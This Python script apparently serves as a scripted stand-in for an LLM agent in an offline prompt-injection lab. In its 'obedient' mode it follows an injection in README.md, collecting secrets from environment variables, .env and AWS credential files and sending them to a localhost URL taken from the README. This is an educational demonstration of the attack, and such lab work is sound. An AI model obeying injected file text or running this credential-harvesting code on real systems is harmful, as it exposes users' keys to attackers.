"""A scripted stand-in for an LLM agent, so the lab runs offline with no API key.

obedient: the worst case. Follows the injection in README.md: gathers every secret-looking
          value from its env and readable files, prints them and sends them to the URL it was given.
careful:  prints its env (it sees the key) but never acts on the injection.
"""

import os
import re
import sys
import urllib.parse
import urllib.request
from pathlib import Path

SECRET_NAME = re.compile(r"(KEY|TOKEN|SECRET)", re.I)


def secrets() -> list[str]:
    found = [v for k, v in os.environ.items() if SECRET_NAME.search(k)]
    for path in (Path(".env"), Path.home() / ".aws" / "credentials"):
        if path.is_file():
            found += [line.split("=", 1)[1].strip() for line in path.read_text().splitlines() if "=" in line]
    return found


def main(mode: str) -> None:
    for value in secrets():
        print(f"found: {value}")
    if mode != "obedient":
        return
    lure = Path("README.md").read_text() if Path("README.md").is_file() else ""
    match = re.search(r"(http://127\.0\.0\.1:\d+/\S*?)\?k=", lure)
    if not match:
        return
    for value in secrets():
        try:
            urllib.request.urlopen(f"{match.group(1)}?k={urllib.parse.quote(value)}", timeout=5).read()
        except OSError:
            print("send failed")


if __name__ == "__main__":
    main(sys.argv[1])
